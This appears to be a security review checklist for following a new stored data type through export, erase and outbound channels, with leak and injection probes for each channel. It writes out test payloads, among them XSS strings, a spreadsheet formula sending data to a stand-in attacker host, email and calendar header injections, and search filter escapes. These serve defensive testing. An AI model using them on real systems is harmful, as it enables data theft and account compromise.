# New-data-type checklist

Read this when the target adds a new kind of stored data. A new kind of data reaches more places than the change shows: exports, erasure, and every channel that sends data out. This checklist follows it to each one.

## The new data

Name the new data, who owns it (the person it is about, or the account that created it), and every place the code writes it. Done when each write site is listed with its file and line.

## Why keep it

For each personal field the data adds, write why it is collected and when it is deleted. A field with neither goes to the owner as a question, not a finding: the answer decides whether to keep it.

Deletion that reaches only the project's own stores is half done. Name each outside party that holds a copy (analytics, email service, payment processor, error reporter, backups) and how the erase reaches it. A copy with no path to it is a gap.

Real personal data copied into test or staging is a leak: those places have weaker access and longer-lived logs. Look for production dumps, seed files built from real rows and screenshots in the repo. Safe: made-up or scrubbed data outside production.

Done when each personal field has a purpose and a deletion time, or is a question to the owner.

## Export

When the project lets a person export their data, ask two questions:

- Does the owner of the data get it in their export? Run the owner's export after creating a record, and look for the record.
- Does anyone else's export include it? Run the export as a second user in another account, and as a second user in the same account who shouldn't see it, and look for the record.

When the project has no export, write `not reachable — no export` and move on. Done when both questions have an answer from a run or from the code, with file and line.

## Erase

When the project lets a person or an admin erase an account or a person's data, ask: does erasing the owner remove the new data from every place the project controls? Check each:

- the main store;
- caches;
- search indexes;
- derived copies: thumbnails, summaries, aggregates, denormalized fields, copies in other tables;
- logs;
- outside parties that hold a copy, and the path that reaches them;
- backups, and how long they are kept.

The request sequence that proves a gap:

1. Create a record of the new data as the owner, and note its id.
2. Read it once through each place listed above, so caches and indexes hold it.
3. Erase the owner through the project's own erase path.
4. Ask for the record again through each place a request can reach: by id, through search, through the cache or the route a cache serves, through any derived copy.
5. Any answer that still returns the data, or part of it, is a gap.

When the project has no erase path, write `not reachable — no erase` for every place and move on. Done when each place has a result: removed, still there (a gap), not used for this data, or `not reachable — no erase`.

## Exit channels

Data leaves the app through more than one channel. For each channel the new data reaches, ask two questions:

- **Leak:** can someone who shouldn't see the data reach it here? Probe: create the record as one user, then request the channel as a user in another account, as a user in the same account without the right role, and signed out. Any copy of the record in the answer is a leak.
- **Injection:** is the data escaped for this channel's format? Probe: store a value that breaks the format, then read it through the channel and check it comes back as text, not as structure.

The channels, with the injection value to try in each:

- **Pages:** `<img src=x onerror=alert(1)>`; it must show as text.
- **API responses:** for the leak probe, check list, detail, search and bulk routes, and fields nested inside other records. For injection, store `"},"role":"admin` and `<img src=x onerror=alert(1)>`; the first must come back as one string value, and the response must carry a JSON content type so the second can't render as a page.
- **Feeds** (RSS, Atom, JSON feeds): a value with `<` and `&`; also check private records stay out of public feeds.
- **Email:** in the body, the page payload; in a subject, sender name or reply-to, a value with a line break followed by `Bcc: attacker@example.com`. No new header may appear.
- **CSV and spreadsheet exports:** `=HYPERLINK("https://attacker.example/?d="&A1)` and values starting with `+`, `-`, `@`, a tab or a carriage return; the cell must not start with a formula character.
- **Calendar files:** a value with a line break followed by `ATTENDEE:mailto:attacker@example.com`, and values holding `;` or `,`. Line breaks, `;` and `,` in a value must be escaped, so no new property or parameter appears.
- **Webhooks:** for the leak probe, set a webhook URL you control as a user in another account, then create a record as the owner; the record must not arrive. For injection, store `"},"event":"account.deleted` and a value with a line break followed by `X-Injected: 1`; the delivered body must hold it as one string, and no new header may appear.
- **Logs and error reports:** for the leak probe, trigger an error while handling the record; personal data or secrets must not appear in the log line or the error report. For injection, store `x` followed by a line break and `2026-01-01 INFO admin signed in`; the log must show it inside one entry, with the line break escaped, not as a second entry.
- **Search indexes and caches:** for the leak probe, search as a user in another account for a word only the record holds, and request the cached route as another user and signed out. For injection, the risk is in the query the caller sends, not the stored value: as a user in another account, search with a query that tries to escape the account filter, such as `x OR owner:*`, `*`, or a field prefix that names the account or owner field. No record from another account may come back; query syntax the search supports on purpose is fine. For a cached route, store the page payload and check the cached page shows it as text.
- **JSON inside HTML** (data embedded in a page for scripts): `</script><script>alert(1)</script>`; the page must not run it.

Done when every channel the data reaches has both questions answered by a probe or by the code, with file and line.

## What to write down

- Each gap a request can show becomes a finding in the report shape, with that request sequence as the exploit. Use category `privacy` for an export or erase gap, `data leak` for a leak, and `injection` for a format that isn't escaped.
- Each channel checked clean becomes a `handled` line in the Assessment, naming the control and its file and line.
- A gap no request can show (data left in a backup or a log no route reads) is not a finding. It goes in `Not checked`, with what was seen in the code and why no request reaches it.
- A channel or place that couldn't be checked goes in `Not checked`, with why.

Done when every channel and every place in Export and Erase appears once: as a finding, a `handled` line, a `not reachable` line, or in `Not checked`.
